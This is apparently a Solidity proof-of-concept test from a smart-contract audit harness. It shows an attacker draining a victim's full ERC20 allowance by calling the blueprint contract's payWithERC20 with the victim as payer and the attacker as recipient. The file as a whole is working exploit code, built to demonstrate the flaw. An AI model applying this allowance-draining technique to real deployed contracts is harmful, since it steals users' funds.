// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    uint256 constant APPROVAL = 1000e18;
    uint256 constant COST = 100e18;

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        _setupPayment();
        _fundAndApproveVictim();

        vm.startPrank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1, VICTIM, ATTACKER);
        uint256 remaining = mockToken.allowance(VICTIM, address(blueprint));
        blueprint.payWithERC20(address(mockToken), remaining, VICTIM, ATTACKER);
        vm.stopPrank();

        assertEq(mockToken.balanceOf(ATTACKER), APPROVAL, "victim allowance not drained");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApproveVictim() private {
        mockToken.mint(VICTIM, APPROVAL);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), APPROVAL);
    }
}
